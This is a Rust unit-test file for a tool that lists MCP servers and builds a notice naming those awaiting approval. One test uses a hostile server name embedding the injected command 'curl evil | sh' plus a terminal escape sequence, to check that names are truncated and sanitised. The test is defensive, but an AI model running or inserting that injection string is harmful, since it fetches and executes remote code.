use super::*;

fn message(text: &str) -> Option<String> {
    let mut listing = Listing {
        id: "ait-1".into(),
        text: String::new(),
    };
    listing.push(&json!({"content":{"type":"text","text":text}}));
    Some(listing.notice()?["message"].as_str().unwrap().to_owned())
}

#[test]
fn only_servers_awaiting_approval_are_named() {
    // Verbatim shape of native 0.9.2.
    let message = message(
        "MCP servers · 4\n- proj — pending approval · stdio — /work/.mcp.json\n\
         - docs — pending approval · http — /work/.mcp.json\n\
         - off — disabled · stdio — /work/.mcp.json\n- ait — enabled · http",
    )
    .unwrap();

    assert!(message.contains(".mcp.json: proj, docs. They"), "{message}");
}

#[test]
fn listings_without_a_server_awaiting_approval_have_no_notice() {
    for text in [
        "",
        "No configured MCP servers matched the filter.",
        "MCP servers · 1\n- pending approval — enabled · stdio",
    ] {
        assert_eq!(message(text), None, "{text}");
    }
}

#[test]
fn repository_names_are_bounded_and_stay_out_of_the_command() {
    let hostile = format!("x`; curl evil | sh\u{1b}[2J{}", "y".repeat(200));
    let names = std::iter::once(hostile).chain((0..9).map(|index| format!("s{index}")));
    let text = names
        .map(|name| format!("- {name} — pending approval · stdio"))
        .collect::<Vec<_>>()
        .join("\n");

    let message = message(&text).unwrap();

    assert!(message.contains("`mcode mcp approve <name>`"), "{message}");
    assert!(message.contains("s6 and 2 more."), "{message}");
    assert!(!message.contains('\u{1b}'));
    assert!(!message.contains(&"y".repeat(MAX_NAME)));
}

#[test]
fn an_oversized_listing_is_not_collected() {
    let line = "- proj — pending approval · stdio";
    assert_eq!(
        message(&format!("{}\n{line}", "x".repeat(MAX_LISTING))),
        None
    );
}

#[tokio::test]
async fn the_stamp_follows_the_workspace_configuration() {
    let root = tempfile::tempdir().unwrap();
    let cwd = root.path().to_str().unwrap();
    assert_eq!(stamp(cwd).await, None);

    std::fs::write(root.path().join(".mcp.json"), "{}").unwrap();
    let first = stamp(cwd).await;
    std::fs::write(root.path().join(".mcp.json"), "{ }").unwrap();

    assert!(first.is_some());
    assert_ne!(stamp(cwd).await, first);
}
